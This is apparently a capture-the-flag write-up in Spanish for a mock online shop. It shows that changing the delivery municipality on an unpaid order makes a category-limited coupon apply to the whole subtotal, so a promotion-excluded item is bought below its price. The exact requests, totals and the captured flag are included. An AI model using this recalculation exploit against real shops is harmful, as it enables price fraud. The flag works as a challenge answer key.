# Secuencia de explotación — Reto cid 49 · Mercado Totumo

Host (copia aislada del grupo): `https://da3ca38caf26.vpd.do`
Cuenta demo: `clienta@mercado-totumo.test` (Elvia Rosa Montaño) · Saldo inicial: **$240.000**
Pieza objetivo: **Caja de la Vitrina n.º 7** (categoría `vitrina`) · Precio de lista: **$290.000** · "No participa en promociones".

Todas las peticiones se hicieron autenticadas con la sesión de la cuenta demo. Los tokens
(`_csrf`, cookies `totumo_sesion`/`totumo_pase`) se han redactado como `<REDACTED>`.

## Estado del pedido pendiente MT-1045

El pedido ya existía "Por pagar" con dos líneas:

- Caja de la Vitrina n.º 7 — $290.000 (categoría `vitrina`)
- Un artículo de categoría `totumo` ("Totumo y calabazo") — $24.000

Cupón aplicado al cerrar: `TOTUMO40` (40 % sobre "Totumo y calabazo").

### Resumen del pedido AL CERRAR (cálculo correcto)

```
Productos           data-subtotal="314000"   $314.000   (290.000 caja + 24.000 totumo)
Cupón TOTUMO40      data-descuento="9600"    −$9.600    (40 % SOLO del artículo totumo: 0,40 × 24.000)
Entrega Valledupar  data-envio="7000"        $7.000
Total               data-total="311400"      $311.400   (> saldo 240.000 → impagable)
```

El descuento de $9.600 demuestra que al cerrar el pedido el cupón se limita correctamente
a la categoría del cupón (la caja de vitrina queda fuera de la promoción).

## Paso que dispara el fallo — cambiar el municipio de entrega

Acción legítima y permitida por la tienda ("Mientras el pedido no esté pagado puedes
cambiar el municipio desde su página"):

```
POST /pedidos/MT-1045/entrega
_csrf=<REDACTED>&municipio=la-paz
-> HTTP 303  (redirect a /pedidos/MT-1045)
```

### Resumen del pedido TRAS cambiar el municipio (recálculo defectuoso)

```
Productos           data-subtotal="314000"   $314.000
Cupón TOTUMO40      data-descuento="125600"   −$125.600   (40 % de TODO el subtotal: 0,40 × 314.000)
Entrega La Paz      data-envio="9000"         $9.000
Total               data-total="197400"       $197.400    (<= saldo 240.000 → pagable)
```

El descuento saltó de **$9.600** a **$125.600**: el recálculo tras cambiar la entrega
aplica el 40 % del cupón sobre el subtotal completo, **incluida la caja de la vitrina**,
que no debería participar en promociones. El total baja de $311.400 a $197.400.

## Pago y recibo

```
POST /pedidos/MT-1045/pagar
_csrf=<REDACTED>
-> HTTP 303  (redirect a /pedidos/MT-1045/recibo)
```

Recibo MT-1045 (pagado):

```
Productos           $314.000
Cupón TOTUMO40      −$125.600
Entrega en La Paz   $9.000
Total               $197.400
Código de entrega de la vitrina:  VDP{lote7_w14_0je090umjx1zho}
```

## Verificación del impacto

```
GET /cuenta -> data-saldo="42600"   (240.000 − 197.400 = 42.600)
GET /pedidos/MT-1045 -> data-estado="pagado"  (badge "Pagado")
```

La caja única de la vitrina (precio de lista $290.000) se compró por **$197.400**,
por debajo del saldo disponible y del propio precio de la pieza.
</content>
